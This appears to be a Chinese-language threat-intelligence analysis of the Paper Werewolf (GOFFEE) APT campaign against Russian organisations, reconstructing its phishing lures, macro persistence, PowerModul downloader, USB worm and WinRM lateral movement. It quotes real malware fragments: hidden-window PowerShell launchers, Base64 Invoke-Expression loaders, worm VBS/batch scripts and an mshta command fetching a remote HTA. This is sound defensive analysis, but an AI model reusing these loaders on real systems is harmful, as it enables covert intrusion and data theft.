# [APT] Paper Werewolf投递伪装俄官方公文与采购函压缩包诱导员工双击运行植入后门案

* **攻击类型**：APT 定向网络间谍攻击（鱼叉式邮件投递 RAR 压缩包、双扩展名伪装系统可执行文件 `explorer.exe`/`xpsrchvw.exe` 远程拉取掩护文档、Word 乱码诱导点击“启用内容”宏、`LOAD` 注册表键值持久化、`PowerModul` / `PowerTaskel` / 商业化改造 `Mythic` 多阶段驻留与 `USB Worm` 移动介质蠕虫）
* **活跃时间与地区**：自 2022 年初起持续针对**俄罗斯联邦**境内机构（2022 年 5 月至 2023 年夏曾部署篡改版 IIS 模块 `Owowa`，2024 年初开始投递经补丁篡改的 `explorer.exe`）；本轮重点披露行动时间为 **2024 年 7 月至 12 月**（2025 年 4 月披露），受攻击行业涵盖俄罗斯大众传媒与电信、建筑、政府机构及能源企业
* **涉事软件与样本**：
  * **威胁组织 / 家族**：Paper Werewolf（又称 GOFFEE）；涉案组件包括 `PowerModul`（PowerShell 下载器）、`PowerTaskel`（基于开源 Medusa 改写的非公开 PowerShell Mythic 代理）、`FlashFileGrabber` / `FlashFileGrabberOffline`（U 盘文件窃取工具）、`FolderFileGrabber`（SMB 共享窃密工具）、`USB Worm`、多态聚合法 HTA `Mythic agent HTA`（`duplicate.hta`）、历史 `Owowa` 及 `Gophish` 钓鱼链路
  * **诱饵与伪装载体**：RAR 压缩包内含双扩展名伪装文档程序（`.pdf.exe`、`.doc.exe`，实质为打入恶意 Shellcode 补丁的 Windows 系统文件 `explorer.exe` 或 `xpsrchvw.exe`）、含宏的恶意 Word 文档（显示乱码与伪造早期 Office 提示图）、以及利用 `shell32.dll` 图标伪装的 U 盘快捷方式
  * **滥用系统/合法工具**：`mshta.exe`、`cmd.exe`、`powershell.exe`、`cscript.exe`、`csc.exe`、Sysinternals `PsExec`（重命名为 `ntuser.exe` 或 `1cv9.exe`）、`WinRM`（`wmiprvse.exe` / `wsmprovhost.exe`，携带 `Ruby WinRM Client` UA）、`explorer.exe`、`xpsrchvw.exe`
  * **C2 地址**：`hxxp://62.113.114[.]117/api/texts/{computer_name}_{username}_{serial_number}`（`PowerModul` 控制端点）；内网横向调用 WinRM `hxxp://192.168.1[.]2:5985/wsman`
  * **样本哈希**：
    * `PowerModul`（`UserCache.ini`，PowerShell，6.66 KB）：SHA-256 `BE1D0FAF1C253FAACBA1059971B01D1D646256D7B2E557DA55ED059542AFDBCD` / SHA-1 `636814C31B78DD291049029A655238D7ADAFF041` / MD5 `60A53D2C653991F086C4E6663D652CF2`
    * `Mythic agent HTA`（`duplicate.hta`，Polyglot HTA，165.32 KB）：SHA-256 `AFC7302D0BD55CFC603FDAF58F5483B0CC00D354274F379C75CFA17F6BA6F97D` / SHA-1 `EF14D5B97E093AABE82C4A1720789A7CF1045F6D` / MD5 `615BD8D70D234F16FC791DCE2FC5BCF0`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（鱼叉式邮件投递 RAR 恶意附件或 Gophish 链接）

* **行为序列与强迫交互**：
  1. 攻击者向俄罗斯境内的媒体、电信、建筑、政府及能源机构员工定向发送携带恶意 RAR 压缩包附件的鱼叉式钓鱼邮件（BI.ZONE 亦记录到该组织结合 `Gophish` 链接及加密内容诱饵文档开展投放）。
  2. 目标员工下载并解压 RAR 压缩包后，面对两种不同的诱饵呈现形态：
     * **路径一（双扩展名伪装可执行文件）**：包内放置利用 `.pdf.exe` 或 `.doc.exe` 双扩展名伪装成办公文档的可执行文件。
     * **路径二（含 VBA 宏的 Word 诱饵文档）**：包内放置携带恶意宏代码的 Microsoft Office Word 文档，打开后画面故意显示乱码文本。
* **真实诱骗原话 / 界面文案**：原文未披露钓鱼邮件正文原文；包内文件采用双扩展名 `.pdf.exe`、`.doc.exe` 命名伪装。

#### 阶段 2：诱导双击运行与点击“启用内容”宏提示

* **行为序列与强迫交互**：
  1. **路径一交互**：员工在解压目录中双击看似 PDF 或 Word 文档的 `.pdf.exe` / `.doc.exe` 可执行文件。该程序实为被打入恶意 Shellcode 补丁的 `explorer.exe` 或 `xpsrchvw.exe`，在双击瞬间主动从 C2 下载一份正常诱饵文档并在前台打开供受害者阅览，同时在后台并行启动恶意活动。
  2. **路径二交互**：员工双击打开 Word 文档后，文档界面刻意呈现混乱的编码字符，并在显著位置弹出一张伪装成 Microsoft Office 兼容性警告的提示图片，以“文档由旧版 Word 创建，需启用内容才能正确显示”为由迫使员工点击工具栏上的 **Enable Content（启用内容）** 按钮。
  3. **路径三（U 盘蠕虫二次诱导）**：在已沦陷主机上运行的 `USB Worm` 会将可移动磁盘中最近访问的最多 5 份文件随机改名并设为“隐藏”属性，同时在原目录生成与原文档同名、借用 `shell32.dll` 对应文档图标的快捷方式（`.lnk`），诱导下一位用户在插入 U 盘后双击该伪装文档图标。
* **真实诱骗原话 / 界面文案**：

> **【恶意 Word 文档内嵌伪造兼容性警告图片原话】**
> * `"This document was created in an earlier version of Microsoft Office Word. For Microsoft Office Word to display the contents correctly, click ‘Enable Content'"`（“此文档是在早期版本的 Microsoft Office Word 中创建的。为使 Microsoft Office Word 正确显示内容，请点击‘启用内容’。”）

#### 阶段 3：宏脚本释放、注册表 `LOAD` 持久化与隐藏窗口链式启动

* **行为序列与强迫交互**：
  1. **双扩展名补丁程序直连 C2**：路径一被双击的补丁版 `explorer.exe` / `xpsrchvw.exe` 在后台执行内嵌 Shellcode 与混淆后的二进制 `Mythic` 代理，立即向 C2 建立通信。
  2. **Word 宏恢复文本并写入 `LOAD` 自启键**：路径二员工一旦点击“启用内容”，宏代码首先隐藏警告图片并通过常规字符替换将乱码还原为可读内容以消除疑虑；随后在当前用户文件夹写入 `UserCache.ini.hta` 与编码后的 PowerShell 文件 `UserCache.ini`（`PowerModul`），并将 `UserCache.ini.hta` 写入注册表键 `HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows` 的 `"LOAD"` 值中，使当前登录用户自动静默触发运行（宏自身不直接拉起子进程）。
  3. **HTA → JS → 隐藏窗口执行 `PowerModul`**：`UserCache.ini.hta` 通过 `cmd.exe` 重定向向磁盘写入 `UserCacheHelper.lnk.js` 并运行；该 JS 脚本调用 WMI `Win32_ProcessStartup` 将 `ShowWindow` 设为 `0`（完全隐藏窗口），在后台执行 `powershell.exe` 读取 `UserCache.ini` 并通过 `Invoke-Expression` 运行 `PowerModul`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：多模块化数据窃密、SYSTEM 提权与 WinRM 内网横向移动

* **行为序列与强迫交互**：
  1. **`PowerModul` 轮询获取 XML 载荷**：`PowerModul` 将主机名、用户名与磁盘序列号拼接至 URL `hxxp://62.113.114[.]117/api/texts/{computer_name}_{username}_{serial_number}` 请求 C2，解析返回的 XML `<Configs>` 中以 Base64 编码的 PowerShell 模块并按 `<CountRuns>` 与 `<Interval>` 循环调度执行；即使离线也可通过 `OfflineWorker()` 解码执行预置载荷。
  2. **本地、U 盘与 SMB 共享文件收割**：下发的模块包括 `FlashFileGrabber` / `FlashFileGrabberOffline`（按 `.doc`、`.docx`、`.pdf`、`.xls`、`.xlsx`、`.pptx`、`.zip`、`.rar`、`.ovpn`、`.ps1` 等 30 余种扩展名拷贝 U 盘文件至 `%TEMP%\CacheStore\connect\<VolumeSerialNumber>\`，并利用 `ftree.db` 与 `%AppData%\internal_profiles.db` 记录 MD5 去重）以及 `FolderFileGrabber`（调用 `New-SmbMapping` 抓取内网远程共享文件）。
  3. **`PowerTaskel` 提权至 SYSTEM 并切换二进制 `Mythic` 代理**：早期 `PowerModul` 用于拉起 PowerShell 版 `Mythic` 代理 `PowerTaskel`，随后通过伪装为 `ntuser.exe` 或 `1cv9.exe`（加 `-s` 参数）的 `PsExec` 工具以 SYSTEM 权限启动 `mshta.exe` 加载远程 HTA，再经 `csc.exe` 编译辅助 DLL 将自配置 x32/x64 `Mythic` Shellcode 注入自身进程内存。
  4. **WinRM 横向投递 Polyglot HTA**：2024 年下半年起，攻击者逐步放弃 `PowerTaskel`，改由二进制 `Mythic` 代理携带 `User-Agent: Ruby WinRM Client` 调用内网主机的 WinRM 服务（端口 `5985`），通过 `wmiprvse.exe` / `wsmprovhost.exe` 远程执行 `mshta.exe https://<domain>.com/.../duplicate.hta`（多态聚合法 Polyglot HTA），自动从 `INetCache` 缓存提取自身前 80% 区域隐藏的 `Mythic` Shellcode 并在内存中运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **宏持久化与无窗口 WMI 启动链**：
   * 注册表持久化键：`HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows` `"LOAD"="C:\Users\<USER_NAME>\UserCache.ini.hta"`。
   * `UserCache.ini.hta` 释放 `UserCacheHelper.lnk.js`（硬编码含当前用户名的完整路径，而非环境变量）：
     ```text
     cmd.exe /c if not exist "C:\Users\user\UserCacheHelper.lnk.js" echo var objService = GetObject("winmgmts:\\\\.\\root\\cimv2");var objStartup = objService.Get("Win32_ProcessStartup");var objConfig = objStartup.SpawnInstance_();objConfig.ShowWindow = 0;var processClass = objService.Get("Win32_Process");var command = "powershell.exe -c \"$raw= Get-Content C:\\Users\\user\\UserCache.ini;Invoke-Expression $raw\"";var result = processClass.Create(command, null, objConfig, 0); > C:\Users\user\UserCacheHelper.lnk.js
     ```
2. **`PowerModul` C2 协议与离线执行函数 `OfflineWorker()`**：
   * C2 XML 响应格式：
     ```xml
     <Configs>
     <Config>
     <Module>ZnVuY3Rpb24gQ3JlYXRlVkJTRmlsZSgkYkJkcmxzRCwgJGlMc1FybVQsIC....==</Module>
     <CountRuns>250</CountRuns>
     <Interval>1</Interval>
     </Config>
     ```
   * 离线触发器 `OfflineWorker()`：
     ```powershell
     function OfflineWorker() {
         try {
             $___offlineFlash = 'ZnVuY3Rpb24gUnVuKCl7DQokaWQgPSBnZXQtcmFuZG9tDQokY29kZSA9IE…….=';
             if($___offlineFlash -ne ''){
                 $___flashOfflineDecoded = FromBase64 $___offlineFlash;
                 Invoke-Expression($___flashOfflineDecoded);
             }
         }
         catch{}
     }
     ```
3. **`USB Worm` 隐藏载荷与伪装触发脚本**：
   * 蠕虫向 U 盘写入隐藏文件 `UserCache.ini`、随机名 `.bat`、`.vbs` 以及按 `LastAccessTime` 排序选取的最多 5 个文档同名快捷方式（分配 `shell32.dll` 图标）：
   * VBS 脚本示例：
     ```vbscript
     Set WshShell = WScript.CreateObject("WScript.Shell")
     WshShell.Run Chr(34) & ".\zermndzg.bat" & Chr(34), 0, False
     WshShell.Run Chr(34) & ".\zermndzg.docx" & Chr(34), 1, False
     Set WshShell = Nothing
     ```
   * 批处理脚本示例：
     ```bat
     powershell -exec bypass -windowstyle hidden -nop -c "$raw= [io.file]::ReadAllText(""".\UserCache.ini"""); iex $raw;"
     ```
4. **WinRM 横向移动与 Polyglot HTA（`duplicate.hta`）结构**：
   * 远端触发命令模式包括 `wmiprvse.exe -secured -Embedding -> cmd.exe /C mshta.exe https://<domain>.com/<word>/<word>/<word>/<word>/<word>.hta` 及 `wsmprovhost.exe -> mshta.exe ...`。
   * `duplicate.hta`（约 180 KB / 样本 `165.32 KB`）采用多态文件结构：文件前约 80% 为自配置 `Mythic` 代理 Shellcode，紧随两段以换行分隔的 Base64 编码 PowerShell 脚本，末尾为 HTA 正文。
   * 嵌入的 JScript 在 `INetCache` 中搜索含特定魔术字符串的缓存文件后释放 `settings.js` 与 `settings.ps1`（并设定 10 秒定时器自删除）：
     ```powershell
     powershell.exe -c "$INbqDKHp = \"C:\\\\Users\\\\[username]\\\\AppData\\\\Local\\\\Microsoft\\\\Windows\\\\INetCache\\\\IE\\\\duplicate````[1````].hta\";$OdfUfjp = get-content $env:USERPROFILE\\settings.ps1;$KWfWXqek=1;Invoke-Expression $OdfUfjp;$KWfWXqek=2;Invoke-Expression $OdfUfjp;$KWfWXqek=3;Invoke-Expression $OdfUfjp;"
     ```
   * `settings.ps1` 通过定位 `<HTA:APPLICATION` 标签前三行的 Base64 脚本，分三次（`$KWfWXqek = 1, 2, 3`）依次声明辅助函数、编译用于执行 Shellcode 的辅助 DLL，并分配内存加载 `$INbqDKHp` 文件前部的 `Mythic` Shellcode。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [GOFFEE's recent attacks: new tools and techniques | Kaspersky Securelist](https://securelist.com/goffee-apt-new-attacks/116139)
  * [Espionage cluster Paper Werewolf engages in destructive behavior | BI.ZONE](https://bi.zone/eng/expertise/blog/paper-werewolf-sovmeshchaet-kibershpionazh-s-destruktivnymi-deystviyami)
